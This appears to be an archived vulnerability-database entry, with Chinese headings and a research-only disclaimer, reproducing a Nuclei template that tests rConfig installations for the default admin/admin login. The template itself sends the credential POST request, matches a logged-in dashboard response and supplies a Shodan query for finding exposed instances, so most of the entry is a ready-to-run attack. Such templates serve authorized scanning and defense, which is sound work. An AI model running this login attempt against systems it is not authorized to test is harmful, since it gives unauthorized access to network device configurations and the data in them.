---
title: 'rconfig-default-login: rConfig - Default Login'
cve: ''
severity: 高危
type: ''
vendor: rconfig
product: rConfig
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rconfig-default-login.yaml
biupoc_url: https://poc.biu.life/ti/KjgFPqGhfySGiC_ByVpL7XAUQnmiv5F6HyKlnHD8mx64lvY9jaloXXscOjiqFGvvGUg3ShnlilhkQ11z
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rconfig-default-login.yaml
- https://s4e.io/tools/rconfig-default-login-scanner
- https://docs.rconfig.com/system-management/users/
- https://github.com/rconfig
- https://kashz.gitbook.io/kashz-jewels/services/rconfig-management
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rconfig-default-login.yaml
- https://www.rconfig.com/demo
---

# rconfig-default-login: rConfig - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KjgFPqGhfySGiC_ByVpL7XAUQnmiv5F6HyKlnHD8mx64lvY9jaloXXscOjiqFGvvGUg3ShnlilhkQ11z) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：rConfig
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

rConfig contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: rconfig-default-login

info:
  name: rConfig - Default Login
  author: theamanrawat
  severity: high
  description: |
    rConfig contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://github.com/rconfig/rconfig
  classification:
    cpe: cpe:2.3:a:rconfig:rconfig:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: rconfig
    product: rconfig
    shodan-query: http.title:"rConfig"
  tags: rconfig,default-login,vuln

http:
  - raw:
      - |
        GET /login.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /lib/crud/userprocess.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&pass={{password}}&sublogin=1

    attack: pitchfork
    payloads:
      username:
        - "admin"
      password:
        - "admin"
    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "Logged in as"
          - "rConfig - Configuration Management"
          - "dashboadFieldSet"
        condition: and

      - type: word
        part: header_2
        words:
          - text/html

      - type: status
        part: header_2
        status:
          - 200
# digest: 4a0a00473045022100f797f3bef2cfb171176a065d6e7642a3885b3a2b71d0c0da9c2a6eb3df91886e02200d9d8894856d68c8d475e97b5afb4cd2de313dabf4059ef526186c2320377e9a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rconfig-default-login-rconfig-default-login.yaml`](../../pocs/2025/2025_rconfig-default-login-rconfig-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rconfig-default-login.yaml
- https://s4e.io/tools/rconfig-default-login-scanner
- https://docs.rconfig.com/system-management/users/
- https://github.com/rconfig
- https://kashz.gitbook.io/kashz-jewels/services/rconfig-management
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rconfig-default-login.yaml
- https://www.rconfig.com/demo
